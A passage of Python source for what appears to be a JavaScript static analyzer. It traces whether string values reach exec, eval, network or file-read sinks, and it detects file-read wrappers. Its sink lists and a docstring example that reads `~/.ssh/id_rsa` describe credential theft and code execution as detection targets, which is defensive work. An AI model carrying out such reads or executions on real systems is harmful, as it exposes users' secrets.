        arguments is not None
        and arguments.type == "arguments"
        and owner is not None
        and owner.type == "new_expression"
        and _text(owner.child_by_field_name("constructor") or owner) == "Set"
    )


def _object_key(node) -> bool:
    if node.type != "property_identifier":
        return False
    pair = node.parent
    return (
        pair is not None
        and pair.type == "pair"
        and pair.child_by_field_name("key") == node
        and pair.parent is not None
        and pair.parent.type == "object"
    )


def data_site_syntax(source: str, offset: int) -> DataSiteSyntax:
    """Facts about the character `offset` slot seen through the full syntax tree. Unknown if there is no tree (over 4 MiB or no parser) (`known=False`)."""

    tree = _tree(source)
    if tree is None:
        return DataSiteSyntax()
    kind = classify(source, offset)
    byte_offset = char_to_byte(source, offset)
    node = tree.root_node.descendant_for_byte_range(byte_offset, byte_offset)
    if node is None:
        return DataSiteSyntax()
    return DataSiteSyntax(
        known=True,
        string=kind.string,
        regex=kind.regex,
        sink_argument=kind.sink_argument,
        request_argument=_request_argument(node),
        list_element=kind.string and _list_element(node),
        object_key=_object_key(node),
    )


class ValueUse(StrEnum):
    """Where a string value goes in the same file (`string_value_use`). The earlier ones are the ones that keep the grade."""

    # Goes to the arguments of an exec (`exec` family, `spawn`, `eval`), network request, or
    # file read call.
    SINK = "sink"
    # Tracing got stuck: passed to an unknown function or method, dynamic execution, property
    # assignment, or depth/budget exceeded.
    BLOCKED = "blocked"
    # Exported out of the module (`module.exports`, `exports.x`, `export`). One hop into
    # another file is seen by the caller.
    EXPORTED = "exported"
    # Not used anywhere, or used only for output, comparison, or error messages.
    UNUSED = "unused"


# A call that uses the value as a destination, command, or path. Going into this argument gives
# `ValueUse.SINK` (an unknown call gives `BLOCKED`).
_VALUE_SINK_CALLS = (
    frozenset(_SINK_CALLS)
    | _REQUEST_CALLS
    | {"fork", "execa", "execasync", "eval", "function", "runinnewcontext"}
    | {
        "runinthiscontext",
        "runincontext",
        "compilefunction",
        "importscripts",
        "writefile",
    }
    | {
        "writefilesync",
        "appendfile",
        "appendfilesync",
        "createwritestream",
        "lookup",
        "resolve4",
    }
)
_VALUE_SINK_CONSTRUCTORS = frozenset(
    {
        "websocket",
        "eventsource",
        "request",
        "function",
        "worker",
        "xmlhttprequest",
        "script",
    }
)
# Output shown to a person. If the value goes only here, it is treated as unused.
_OUTPUT_RECEIVERS = frozenset({"console"})
_OUTPUT_METHODS = frozenset({"log", "error", "warn", "info", "debug", "trace"})
_STREAM_OUTPUTS = frozenset({"process.stdout.write", "process.stderr.write"})
# Description argument of a CLI helper (`.option('--x', 'description')`). If the same file defines
# a function or method with the same name, it is treated as blocked.
_HELP_METHODS = frozenset(
    {
        "option",
        "requiredoption",
        "describe",
        "usage",
        "example",
        "epilog",
        "addhelptext",
        "description",
        "command",
        "summary",
    }
)
_BUILTIN_ERRORS = frozenset(
    {
        "Error",
        "TypeError",
        "RangeError",
        "SyntaxError",
        "ReferenceError",
        "EvalError",
        "URIError",
        "AggregateError",
    }
)
# Global functions and static methods that return the value (or part of it) unchanged.
_CARRYING_FUNCTIONS = frozenset(
    {
        "string",
        "encodeuri",
        "encodeuricomponent",
        "decodeuri",
        "decodeuricomponent",
        "json.stringify",
        "json.parse",
        "object.freeze",
        "object.entries",
        "object.values",
        "object.keys",
        "object.fromentries",
        "array.from",
        "array.of",
        "path.join",
        "path.resolve",
        "path.normalize",
        "buffer.from",
        "atob",
        "btoa",
    }
)
_CARRYING_CONSTRUCTORS = frozenset({"url", "string", "array", "set", "map"})
# Methods that take a value and return only true/false or a position.
_QUERY_METHODS = frozenset(
    {
        "includes",
        "startswith",
        "endswith",
        "indexof",
        "lastindexof",
        "test",
        "has",
        "localecompare",
    }
)
_VALUE_CARRYING_METHODS = _CARRYING_METHODS | {
    "split",
    "tolowercase",
    "touppercase",
    "get",
    "values",
    "entries",
}
_COMPARISON_OPERATORS = frozenset(
    {"===", "!==", "==", "!=", "<", ">", "<=", ">=", "instanceof", "in"}
)
# Properties that only display on screen (assignment, `setAttribute`, JSX).
_DISPLAY_PROPERTIES = frozenset(
    {
        "placeholder",
        "textcontent",
        "innertext",
        "title",
        "alt",
        "label",
        "aria-label",
        "aria-description",
    }
)
_EXPORT_TARGETS = re.compile(r"^(?:module\.exports|exports)(?:\.[\w$]+)*$")


class _Stop(Exception):
    def __init__(self, use: ValueUse) -> None:
        super().__init__(use)
        self.use = use


class _ValueFlow:
    """Follows by name and property where a string value goes in the same file (a widened version of `_ShellFlow`).

    Widens destination kinds to exec, network, and file read, and returns one of three results. It stops at once on a slot that keeps the grade (`SINK`, `BLOCKED`),
    records an export (`EXPORTED`) and keeps looking at other uses. Scopes and reassignment are not considered
    (the same name counts as the same value). Uses can only grow, so it errs only in the direction of keeping the grade.
    """

    def __init__(self, source: str, root, *, exports_block: bool = False) -> None:
        self.root = root
        self.aliases = _sink_aliases(source)
        self.functions, self.defined = _value_flow_names(source)
        self.seen: set[tuple[str, int]] = set()
        self.budget = _MAX_NODES
        self.exported = False
        # Re-exporting from another file is the second hop. We do not follow it and treat
        # it as blocked.
        self.exports_block = exports_block

    def _export(self) -> None:
        if self.exports_block:
            raise _Stop(ValueUse.BLOCKED)
        self.exported = True

    def name_reaches(self, name: str, scope, depth: int) -> None:
        key = (name, scope.start_byte)
        if key in self.seen:
            return
        if depth > _SHELL_FLOW_DEPTH:
            raise _Stop(ValueUse.BLOCKED)
        self.seen.add(key)
        stack = [scope]
        while stack:
            if self.budget <= 0:
                raise _Stop(ValueUse.BLOCKED)
            node = stack.pop()
            self.budget -= 1
            if (
                node.type in ("identifier", "shorthand_property_identifier")
                and _text(node) == name
                and not _ShellFlow._defines(node)
            ):
                self.value_reaches(node, depth)
            stack.extend(node.children)

    def _function_param(self, function, index: int, depth: int) -> None:
        params = [p for p in _positional_params(function) if p.type != "comment"]
        if index >= len(params):
            raise _Stop(ValueUse.BLOCKED)
        name = _param_name(params[index])
        body = function.child_by_field_name("body")
        if not name or body is None:
            raise _Stop(ValueUse.BLOCKED)
        self.name_reaches(name, body, depth + 1)

    def _callback_param(self, callback, depth: int) -> None:
        callback = _unwrap(callback)
        if callback is not None and callback.type == "identifier":
            callback = self.functions.get(_text(callback))
        if callback is None or callback.type not in _NESTED_FUNCTION_TYPES:
            raise _Stop(ValueUse.BLOCKED)
        self._function_param(callback, 0, depth)

    def _returned(self, function, depth: int) -> None:
        """A function returns a value. Follow the value at the place where that function was called. Anonymous functions and uses outside a call are blocked."""

        name = _function_name(function) if function is not None else None
        if not name:
            raise _Stop(ValueUse.BLOCKED)
        stack = [self.root]
        while stack:
            if self.budget <= 0:
                raise _Stop(ValueUse.BLOCKED)
            node = stack.pop()
            self.budget -= 1
            if node.type in ("identifier", "shorthand_property_identifier") and _text(node) == name:
                parent = node.parent
                if (
                    parent is not None
                    and parent.type == "call_expression"
                    and node == parent.child_by_field_name("function")
                ):
                    self.value_reaches(parent, depth + 1)
                elif not _ShellFlow._defines(node):
                    # Passing or exporting the function itself: we do not know
                    # who will call it.
                    raise _Stop(ValueUse.BLOCKED)
            stack.extend(node.children)

    def _call(self, call, carrier, depth: int) -> bool:
        """`carrier` is an argument of `call`. True if the value flows into the call result (the call value is followed further)."""

        fn = _unwrap(call.child_by_field_name("function"))
        args = call.child_by_field_name("arguments")
        if fn is None or args is None:
            raise _Stop(ValueUse.BLOCKED)
        positional = [a for a in args.named_children if a.type != "comment"]
        name = _text(fn)
        lowered = name.lower()
        tail = lowered.rsplit(".", 1)[-1]
        if fn.type == "identifier" and name in self.functions:
            if carrier not in positional:
                raise _Stop(ValueUse.BLOCKED)
            self._function_param(self.functions[name], positional.index(carrier), depth)
            return False
        if (
            _shell_run_call(call, carrier, self.aliases)
            or tail in _VALUE_SINK_CALLS
            or tail in self.aliases
        ):
            raise _Stop(ValueUse.SINK)
        if fn.type == "member_expression":
            obj = _unwrap(fn.child_by_field_name("object"))
            obj_text = _text(obj) if obj is not None else ""
            if (
                obj_text in _OUTPUT_RECEIVERS and tail in _OUTPUT_METHODS
            ) or lowered in _STREAM_OUTPUTS:
                return False
            if tail in _HELP_METHODS and tail not in self.defined:
                return False
            if tail == "setattribute" and len(positional) >= 2 and carrier == positional[1]:
                first = positional[0]
                if first.type == "string" and _text(first)[1:-1].lower() in _DISPLAY_PROPERTIES:
                    return False
                raise _Stop(ValueUse.BLOCKED)
            if tail in _COLLECTING_METHODS and obj is not None and obj.type == "identifier":
                self.name_reaches(_text(obj), self.root, depth + 1)
                return False
            if (
                tail == "assign"
                and obj_text == "Object"
                and positional
                and carrier != positional[0]
            ):
                target = _unwrap(positional[0])
                if target is not None and target.type == "identifier":
                    self.name_reaches(_text(target), self.root, depth + 1)
                elif target is None or target.type != "object":
                    raise _Stop(ValueUse.BLOCKED)
                return True
            if tail == "concat":
                return True
        if lowered in _CARRYING_FUNCTIONS:
            return True
        if fn.type == "identifier" and name in _BUILTIN_ERRORS:
            return False
        raise _Stop(ValueUse.BLOCKED)

    def _new(self, new, depth: int) -> bool:
        constructor = new.child_by_field_name("constructor")
        name = _text(constructor) if constructor is not None else ""
        if name in _BUILTIN_ERRORS:
            return False
        tail = name.lower().rsplit(".", 1)[-1]
        if tail in _VALUE_SINK_CONSTRUCTORS:
            raise _Stop(ValueUse.SINK)
        if tail in _CARRYING_CONSTRUCTORS:
            return True
        raise _Stop(ValueUse.BLOCKED)

    def _thrown_outside_try(self, node) -> bool:
        cur = node.parent
        while cur is not None and cur.type not in _FUNCTION_SCOPE_TYPES:
            if cur.type == "try_statement":
                return False
            cur = cur.parent
        return True

    def value_reaches(self, node, depth: int) -> None:
        """Looks at where the value of `node` (or a value that contains it) goes. Raises `_Stop` when it is blocked or reaches a destination."""

        if depth > _SHELL_FLOW_DEPTH:
            raise _Stop(ValueUse.BLOCKED)
        cur = node
        for _ in range(80):
            parent = cur.parent
            if parent is None:
                return
            kind = parent.type
            if kind in (
                "template_substitution",
                "template_string",
                "string",
                "array",
                "parenthesized_expression",
                "spread_element",
                "object",
                "await_expression",
                "sequence_expression",
                "as_expression",
                "non_null_expression",
                "satisfies_expression",
            ):
                cur = parent
                continue
            if kind == "binary_expression":
                operator = parent.child_by_field_name("operator")
                if operator is not None and _text(operator) in _COMPARISON_OPERATORS:
                    return
                cur = parent
                continue
            if kind == "ternary_expression":
                if cur == parent.child_by_field_name("condition"):
                    return
                cur = parent
                continue
            if kind == "unary_expression":
                return
            if kind in (
                "if_statement",
                "while_statement",
                "do_statement",
                "switch_case",
                "expression_statement",
            ):
                return
            if kind == "pair":
                if cur != parent.child_by_field_name("value"):
                    raise _Stop(ValueUse.BLOCKED)
                cur = parent
                continue
            if kind == "subscript_expression":
                if cur != parent.child_by_field_name("object"):
                    raise _Stop(ValueUse.BLOCKED)
                cur = parent
                continue
            if kind == "member_expression":
                if cur != parent.child_by_field_name("object"):
                    raise _Stop(ValueUse.BLOCKED)
                prop = parent.child_by_field_name("property")
                method = _text(prop).lower() if prop is not None else ""
                call = parent.parent
                if (
                    call is not None
                    and call.type == "call_expression"
                    and parent == call.child_by_field_name("function")
                ):
                    args = call.child_by_field_name("arguments")
                    positional = (
                        [a for a in args.named_children if a.type != "comment"]
                        if args is not None
                        else []
                    )
                    if method in _ELEMENT_CALLBACK_METHODS and positional:
                        self._callback_param(positional[0], depth + 1)
                        if method in _VALUE_CARRYING_METHODS:
                            cur = call
                            continue
                        return
                    if method in _QUERY_METHODS:
                        return
                    if method in _VALUE_CARRYING_METHODS:
                        cur = call
                        continue
                    raise _Stop(ValueUse.BLOCKED)
                if method == "length":
                    return
                cur = parent  # property read: takes out part of a value
                continue
            if kind == "arguments":
                owner = parent.parent
                if owner is None:
                    raise _Stop(ValueUse.BLOCKED)
                if owner.type == "new_expression":
                    if not self._new(owner, depth):
                        return
                    cur = owner
                    continue
                if owner.type != "call_expression":
                    raise _Stop(ValueUse.BLOCKED)
                if not self._call(owner, cur, depth):
                    return
                cur = owner
                continue
            if kind == "throw_statement":
                if self._thrown_outside_try(parent):
                    return
                raise _Stop(ValueUse.BLOCKED)
            if kind == "variable_declarator":
                if cur != parent.child_by_field_name("value"):
                    raise _Stop(ValueUse.BLOCKED)
                declaration = parent.parent
                if (
                    declaration is not None
                    and declaration.parent is not None
                    and declaration.parent.type == "export_statement"
                ):
                    self._export()
                target = parent.child_by_field_name("name")
                if target is None:
                    raise _Stop(ValueUse.BLOCKED)
                for name in (
                    _binding_names(target) if target.type != "identifier" else {_text(target)}
                ):
                    self.name_reaches(name, self.root, depth + 1)
                return
            if kind in ("assignment_expression", "augmented_assignment_expression"):
                if cur != parent.child_by_field_name("right"):
                    raise _Stop(ValueUse.BLOCKED)
                target = parent.child_by_field_name("left")
                if target is None:
                    raise _Stop(ValueUse.BLOCKED)
                if target.type == "identifier":
                    self.name_reaches(_text(target), self.root, depth + 1)
                    return
                if target.type == "member_expression":
                    if _EXPORT_TARGETS.match(_text(target).replace(" ", "")):
                        self._export()
                        return
                    prop = target.child_by_field_name("property")
                    if prop is not None and _text(prop).lower() in _DISPLAY_PROPERTIES:
                        return
                raise _Stop(ValueUse.BLOCKED)
            if kind == "export_statement":
                self._export()
                return
            if kind == "export_specifier":
                self._export()
                return
            if kind in ("jsx_attribute", "jsx_expression"):
                if kind == "jsx_expression":
                    cur = parent
                    continue
                attribute = parent.named_children[0] if parent.named_children else None
                if attribute is not None and _text(attribute).lower() in _DISPLAY_PROPERTIES:
                    return
                raise _Stop(ValueUse.BLOCKED)
            if kind == "for_in_statement":
                if cur != parent.child_by_field_name("right"):
                    raise _Stop(ValueUse.BLOCKED)
                left = parent.child_by_field_name("left")
                body = parent.child_by_field_name("body")
                if left is None or body is None:
                    raise _Stop(ValueUse.BLOCKED)
                for name in _binding_names(left):
                    self.name_reaches(name, body, depth + 1)
                return
            if kind == "return_statement" or (
                kind == "arrow_function" and cur == parent.child_by_field_name("body")
            ):
                function = parent if kind == "arrow_function" else parent.parent
                while function is not None and function.type not in _NESTED_FUNCTION_TYPES:
                    function = function.parent
                self._returned(function, depth)
                return
            raise _Stop(ValueUse.BLOCKED)
        raise _Stop(ValueUse.BLOCKED)

    def outcome(self, run: Callable[[], None]) -> ValueUse:
        try:
            run()
        except _Stop as stop:
            return stop.use
        except RecursionError:
            return ValueUse.BLOCKED
        return ValueUse.EXPORTED if self.exported else ValueUse.UNUSED


@_per_tree(maxsize=2)
def _value_flow_names(source: str) -> tuple[dict[str, Any], frozenset[str]]:
    """Same-file functions and the names of methods and function properties defined in the file. Tied to the tree so each candidate does not rescan."""

    tree = _tree(source)
    if tree is None:
        return {}, frozenset()
    return _local_functions(tree.root_node), _defined_member_names(tree.root_node)


def _defined_member_names(root) -> frozenset[str]:
    """Names (lowercase) of methods and function properties defined in the same file: `obj.usage = ...`, `{ usage() {} }`, `class { usage() {} }`."""

    names: set[str] = set()
    stack, seen = [root], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        if node.type == "method_definition":
            name = node.child_by_field_name("name")
            if name is not None:
                names.add(_text(name).strip("'\"").lower())
        elif node.type == "pair":
            value = _unwrap(node.child_by_field_name("value"))
            key = node.child_by_field_name("key")
            if key is not None and value is not None and value.type in _NESTED_FUNCTION_TYPES:
                names.add(_text(key).strip("'\"").lower())
        elif node.type == "assignment_expression":
            left = node.child_by_field_name("left")
            if left is not None and left.type == "member_expression":
                prop = left.child_by_field_name("property")
                if prop is not None:
                    names.add(_text(prop).lower())
        elif node.type in _NESTED_FUNCTION_TYPES:
            name = _function_name(node)
            if name:
                names.add(name.lower())
        stack.extend(node.children)
    return frozenset(names)


def string_value_use(source: str, offset: int) -> ValueUse:
    """Where the string value at character `offset` goes in the same file.

    Follows names, object properties (including destructuring), same-file function arguments, returns, and array iteration. `SINK` if it reaches an exec, network, or file read argument,
    `BLOCKED` if passed to an unknown function or executed dynamically, `EXPORTED` if exported, and `UNUSED` if not used anywhere
    or used only for output or comparison. `BLOCKED` if there is no syntax tree (over 4 MiB, no parser, or slot not found).
    """

    tree = _tree(source)
    if tree is None:
        return ValueUse.BLOCKED
    byte_offset = char_to_byte(source, offset)
    node = tree.root_node.descendant_for_byte_range(byte_offset, byte_offset)
    if node is None:
        return ValueUse.BLOCKED
    flow = _ValueFlow(source, tree.root_node)
    return flow.outcome(lambda: flow.value_reaches(node, 0))


_IMPORT_SOURCE_TYPES = frozenset({"import_statement", "export_statement"})


def imported_value_use(source: str, specifiers: frozenset[str]) -> ValueUse:
    """What another file does with a module value it loads through `specifiers`: one hop beyond `string_value_use`.

    Follows the `require('<spec>')` call value and names bound with `import ... from '<spec>'`. `BLOCKED` if re-exported (including
    `export ... from`) or called by dynamic `import()`. `BLOCKED` if there is no syntax tree.
    """

    tree = _tree(source)
    if tree is None:
        return ValueUse.BLOCKED
    flow = _ValueFlow(source, tree.root_node, exports_block=True)

    def run() -> None:
        stack, seen = [tree.root_node], 0
        while stack and seen < _MAX_NODES:
            node = stack.pop()
            seen += 1
            if node.type == "call_expression":
                fn = node.child_by_field_name("function")
                args = node.child_by_field_name("arguments")
                first = args.named_children[0] if args is not None and args.named_children else None
                if (
                    fn is not None
                    and first is not None
                    and first.type == "string"
                    and _text(first)[1:-1] in specifiers
                ):
                    if fn.type == "import" or _text(fn) != "require":
                        raise _Stop(ValueUse.BLOCKED)
                    flow.value_reaches(node, 0)
            elif node.type in _IMPORT_SOURCE_TYPES:
                spec = node.child_by_field_name("source")
                if spec is not None and _text(spec)[1:-1] in specifiers:
                    if node.type == "export_statement":
                        raise _Stop(ValueUse.BLOCKED)
                    for clause in node.named_children:
                        if clause.type != "import_clause":
                            continue
                        names: set[str] = set()
                        for part in clause.named_children:
                            if part.type == "identifier":
                                names.add(_text(part))
                            elif part.type == "namespace_import":
                                names.update(
                                    _text(c) for c in part.named_children if c.type == "identifier"
                                )
                            elif part.type == "named_imports":
                                for spec_node in part.named_children:
                                    alias = spec_node.child_by_field_name(
                                        "alias"
                                    ) or spec_node.child_by_field_name("name")
                                    if alias is not None:
                                        names.add(_text(alias))
                        for name in names:
                            flow.name_reaches(name, tree.root_node, 1)
            stack.extend(node.children)
        if stack:
            raise _Stop(ValueUse.BLOCKED)

    return flow.outcome(run)


# Calls that read file contents. The read-wrapper decision looks only at functions that call these
# names directly.
_READ_CALLS = frozenset({"readfile", "readfilesync", "createreadstream"})
_READ_CALL_TEXT = re.compile(r"readfile|createreadstream", re.IGNORECASE)


def _param_name(param) -> str | None:
    """The name in `p` or `p = default`. None for destructuring and rest parameters."""

    if param.type == "assignment_pattern":
        param = param.child_by_field_name("left")
    return _text(param) if param is not None and param.type == "identifier" else None


def _rebinds(body, name: str) -> bool:
    """Whether `name` is assigned again or newly declared with the same name inside the function body."""

    stack, seen = [body], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        kind = node.type
        if kind in ("assignment_expression", "augmented_assignment_expression"):
            left = node.child_by_field_name("left")
            if left is not None and left.type == "identifier" and _text(left) == name:
                return True
        elif kind == "update_expression":
            if any(c.type == "identifier" and _text(c) == name for c in node.named_children):
                return True
        elif kind == "variable_declarator":
            target = node.child_by_field_name("name")
            if target is not None and name in _binding_names(target):
                return True
        elif kind in _NESTED_FUNCTION_TYPES and any(
            _param_name(p) == name for p in _positional_params(node)
        ):
            return True
        stack.extend(node.children)
    return False


def _function_name(function) -> str | None:
    """`f` in `function f(...) {...}`, and `f` in `const f = (...) => ...` or `const f = function (...) {...}`."""

    if function.type in ("function_declaration", "generator_function_declaration"):
        name = function.child_by_field_name("name")
    else:
        holder = function.parent
        while holder is not None and holder.type == "parenthesized_expression":
            holder = holder.parent
        if holder is None or holder.type != "variable_declarator":
            return None
        if _unwrap(holder.child_by_field_name("value")) != function:
            return None
        name = holder.child_by_field_name("name")
    return _text(name) if name is not None and name.type == "identifier" else None


def _declaring_function(node, name: str):
    """The nearest enclosing function that declares `name` as a parameter, and that parameter's position. None if there is none."""

    function = node.parent
    while function is not None:
        if function.type in _NESTED_FUNCTION_TYPES:
            params = [p for p in _positional_params(function) if p.type != "comment"]
            names = [_param_name(p) for p in params]
            if name in names:
                return function, names.index(name)
        function = function.parent
    return None


@lru_cache(maxsize=4)
def _read_wrappers(source: str) -> frozenset[tuple[str, int]]:
    """(name, path parameter position, 0-based) of file-read wrappers defined in the same file.

    Only functions that pass the parameter **unchanged** as the first argument of a file-read call count. If there is processing (`path.join(base, p)`),
    reassignment, or a redeclaration with the same name, it is not a wrapper. Only `function f(p) {...}` declarations and `const f = (p) => ...` or
    `const f = function (p) {...}` are considered; if several functions are defined with the same name, only the positions that are wrappers in all of them remain.
    """

    if not _READ_CALL_TEXT.search(source):
        return frozenset()
    tree = _tree(source)
    if tree is None:
        return frozenset()
    definitions: defaultdict[str, list[int]] = defaultdict(list)
    reads = []
    stack, seen = [tree.root_node], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        if node.type in _NESTED_FUNCTION_TYPES:
            name = _function_name(node)
            if name is not None:
                definitions[name].append(node.id)
        elif node.type == "call_expression":
            fn = node.child_by_field_name("function")
            args = node.child_by_field_name("arguments")
            if (
                fn is not None
                and args is not None
                and (_text(fn).lower().rsplit(".", 1)[-1].strip() in _READ_CALLS)
            ):
                first = next((a for a in args.named_children if a.type != "comment"), None)
                if first is not None and first.type == "identifier":
                    reads.append((node, _text(first)))
        stack.extend(node.children)
    positions: defaultdict[int, set[int]] = defaultdict(set)
    checked: dict[tuple[int, str], bool] = {}
    for call, param in reads:
        declared = _declaring_function(call, param)
        if declared is None or _function_name(declared[0]) is None:
            continue
        function, position = declared
        key = (function.id, param)
        if key not in checked:
            body = function.child_by_field_name("body")
            checked[key] = body is not None and not _rebinds(body, param)
        if checked[key]:
            positions[function.id].add(position)
    wrappers: set[tuple[str, int]] = set()
    for name, ids in definitions.items():
        common = set.intersection(*(positions.get(i, set()) for i in ids))
        wrappers.update((name, position) for position in common)
    return frozenset(wrappers)


def is_read_wrapper_argument(source: str, offset: int) -> bool:
    """Whether character `offset` is inside the path argument slot of a call to a file-read wrapper in the same file.

    The path string in `safeReadFile(path.join(os.homedir(), ".ssh/id_rsa"))`. Only calls made by bare name are
    considered (`obj.safeReadFile(...)` cannot be said to be this file's function).
    """

    wrappers = _read_wrappers(source)
    if not wrappers:
        return False
    tree = _tree(source)
    if tree is None:
        return False
    byte_offset = char_to_byte(source, offset)
    cur = tree.root_node.descendant_for_byte_range(byte_offset, byte_offset)
    depth = 0
    while cur is not None and depth < 40:
        parent = cur.parent
        call = parent.parent if parent is not None and parent.type == "arguments" else None
        fn = call.child_by_field_name("function") if call is not None else None
        if (
            parent is not None
            and call is not None
            and call.type == "call_expression"
            and fn is not None
            and fn.type == "identifier"
        ):
            args = [a for a in parent.named_children if a.type != "comment"]
            position = next((i for i, a in enumerate(args) if a == cur), None)
            if position is not None and (_text(fn), position) in wrappers:
                return True
        cur = parent
        depth += 1
    return False


def _binding_names(pattern) -> set[str]:
    """Names introduced by a binding pattern, excluding object property keys."""
    names, pending = set(), [pattern] if pattern is not None else []
    while pending:
        node = pending.pop()
        if node.type in {"identifier", "shorthand_property_identifier_pattern"}:
            names.add(_text(node))
        elif node.type in {"pair_pattern", "assignment_pattern"}:
            field = "value" if node.type == "pair_pattern" else "left"
            child = node.child_by_field_name(field)
            if child is not None:
                pending.append(child)
        else:
            pending.extend(node.named_children)
    return names


# Expressions that build a new value; writing into one changes no existing name.
_FRESH_VALUE_TYPES = frozenset(
    {
        "object",
        "array",
        "function_expression",
        "function",
        "arrow_function",
        "class",
        "generator_function",
        "new_expression",
        "string",
        "template_string",
        "number",
        "regex",
        "true",
        "false",
        "null",
    }
)


def _primitive_value(node) -> bool:
    """Whether `node` always evaluates to a primitive -- a value that cannot stand in for an API."""
    while node is not None and node.type == "parenthesized_expression":
        node = node.named_children[-1] if node.named_children else None
    if node is None:
        return False
    if node.type in {"string", "template_string", "number", "true", "false", "null"}:
        return True
    if node.type == "unary_expression":
        operator = node.child_by_field_name("operator")
        return operator is not None and _text(operator) != "delete"
    if node.type == "binary_expression":
        operator = node.child_by_field_name("operator")
        if operator is not None and _text(operator) not in {"||", "&&", "??"}:
            return True
        return _primitive_value(node.child_by_field_name("left")) and _primitive_value(
            node.child_by_field_name("right")
        )
    if node.type == "ternary_expression":
        return _primitive_value(node.child_by_field_name("consequence")) and _primitive_value(
            node.child_by_field_name("alternative")
        )
    return False


def _data_write_base(node, target) -> str | None:
    """The name whose property a primitive write (`a.b.c = "x"`, `a.n++`) changes, if that is all it does."""
    if target is None or target.type != "member_expression":
        return None
    if node.type == "assignment_expression":
        if not _primitive_value(node.child_by_field_name("right")):
            return None
    elif node.type == "augmented_assignment_expression":
        operator = node.child_by_field_name("operator")
        if operator is None or _text(operator) in {"||=", "&&=", "??="}:
            return None
    elif node.type != "update_expression":
        return None
    base = target
    while base is not None and base.type in {"member_expression", "subscript_expression"}:
        base = base.child_by_field_name("object")
    return _text(base) if base is not None and base.type == "identifier" else None


def _mutation_roots(target) -> set[str]:
    """Names whose value an assignment or deletion through `target` may change.

    `(r = a.b = {...}).c = 1` changes what `r` and `a` hold, not the names used
    inside the new object. Other expression kinds keep `_binding_names`.
    """
    node = target
    while node is not None and node.type in {"member_expression", "subscript_expression"}:
        node = node.child_by_field_name("object")
    if node is None or node.type in _FRESH_VALUE_TYPES:
        return set()
    if node.type in {"parenthesized_expression", "sequence_expression"}:
        parts = node.named_children
        return _mutation_roots(parts[-1]) if parts else set()
    if node.type in {"assignment_expression", "augmented_assignment_expression"}:
        return _mutation_roots(node.child_by_field_name("left")) | _mutation_roots(
            node.child_by_field_name("right")
        )
    if node.type == "binary_expression":
        operator = node.child_by_field_name("operator")
        if operator is not None and _text(operator) in {"||", "&&", "??"}:
            return _mutation_roots(node.child_by_field_name("left")) | _mutation_roots(
                node.child_by_field_name("right")
            )
    if node.type == "ternary_expression":
        return _mutation_roots(node.child_by_field_name("consequence")) | _mutation_roots(
            node.child_by_field_name("alternative")
        )
    return _binding_names(node)


def _function_scope(node):
    """The nearest enclosing function or program node — where a `var` declaration lives."""
    scope = node.parent
    while scope is not None and scope.type not in _FUNCTION_SCOPE_TYPES:
        scope = scope.parent
    return scope


def _preceding_in_scope(binding, use) -> bool:
    """Conservative lexical visibility; block-local declarations never leak out."""
    if binding is None or binding.end_byte > use.start_byte:
        return False
    scope = binding.parent
    while scope is not None and scope.type not in {"program", "statement_block"}:
        scope = scope.parent
    return scope is not None and scope.start_byte <= use.start_byte < scope.end_byte


class _ApiBindings:
    """Conservative import/global identities shared by the new AST observations.

    Ambiguous declarations, shadowing and mutations invalidate an identity.
    A declaration shadows a global only inside the function scope it lives in.
    This intentionally does not infer arbitrary objects from method names.
    """

    def __init__(self, tree) -> None:
        self.nodes: list[Any] = []
        self.declarations: Counter[str] = Counter()
        self.scopes: defaultdict[str, list[Any]] = defaultdict(list)
        self.mutated: set[str] = set()
        self.values: dict[str, Any] = {}
        self.declared_at: dict[str, Any] = {}
        self.imports: dict[str, str] = {}
        # Memo of the result of `_declared_around`. The declaration scopes (`scopes`) do
        # not change after the declaration
        # collection in `__init__` finishes, and the result is decided only by the name
        # and the use position (start byte).
        self._around: dict[tuple[str, int], bool] = {}
        if tree is None or tree.root_node.has_error:
            return
        pending = [tree.root_node]
        while pending and len(self.nodes) < _MAX_NODES:
            node = pending.pop()
            self.nodes.append(node)
            pending.extend(node.named_children)
        if pending:
            self.nodes.clear()
            return
        data_writes: list[tuple[str, Any]] = []
        for position, node in enumerate(self.nodes):
            if position % 512 == 0:
                _check_flow_deadline()
            if node.type == "variable_declarator":
                name = node.child_by_field_name("name")
                value = node.child_by_field_name("value")
                for bound in _binding_names(name):
                    self.declarations[bound] += 1
                    self.declared_at[bound] = node
                    self.scopes[bound].append(_function_scope(node))
                if name is not None and value is not None:
                    if name.type == "identifier":
                        self.values[_text(name)] = value
                    elif name.type == "object_pattern":
                        for child in name.named_children:
                            if child.type == "shorthand_property_identifier_pattern":
                                self.values[_text(child)] = (value, _text(child))
                            elif child.type == "pair_pattern":
                                key = child.child_by_field_name("key")
                                target = child.child_by_field_name("value")
                                if (
                                    key is not None
                                    and target is not None
                                    and target.type == "identifier"
                                ):
                                    self.values[_text(target)] = (value, _text(key))
            elif node.type in {"formal_parameters", "catch_clause"}:
                target = (
                    node
                    if node.type == "formal_parameters"
                    else node.child_by_field_name("parameter")
                )
                owner = node.parent if node.type == "formal_parameters" else node
                self._declare(_binding_names(target), owner)
            elif node.type == "arrow_function":
                self._declare(_binding_names(node.child_by_field_name("parameter")), node)
            elif node.type in {
                "function_declaration",
                "function_expression",
                "generator_function",
                "generator_function_declaration",
                "class_declaration",
                "class",
            }:
                # A declaration binds its name in the enclosing scope, an expression only inside itself.
                owner = _function_scope(node) if node.type.endswith("_declaration") else node
                self._declare(_binding_names(node.child_by_field_name("name")), owner)
            elif node.type in {
                "assignment_expression",
                "augmented_assignment_expression",
                "update_expression",
            } or (node.type == "unary_expression" and _text(node).startswith("delete ")):
                target = node.child_by_field_name("left") or node.child_by_field_name("argument")
                if target is not None and target.type == "member_expression":
                    prop = target.child_by_field_name("property")
                    if prop is not None and _text(prop) == "src":
                        # Setting an Image URL does not replace the Image object.
                        continue
                base = _data_write_base(node, target)
                if base is not None:
                    # Decided after all declarations are known: a global stays itself.
                    data_writes.append((base, node))
                    continue
                self.mutated.update(_mutation_roots(target))
            elif node.type == "import_statement":
                module = node.child_by_field_name("source")
                if module is None:
                    continue
                origin = _text(module).strip("'\"").removeprefix("node:")
                for clause in node.named_children:
                    if clause.type != "import_clause":
                        continue
                    for child in clause.named_children:
                        if child.type in {"identifier", "namespace_import"}:
                            for bound in _binding_names(child):
                                self.declarations[bound] += 1
                                self.declared_at[bound] = node
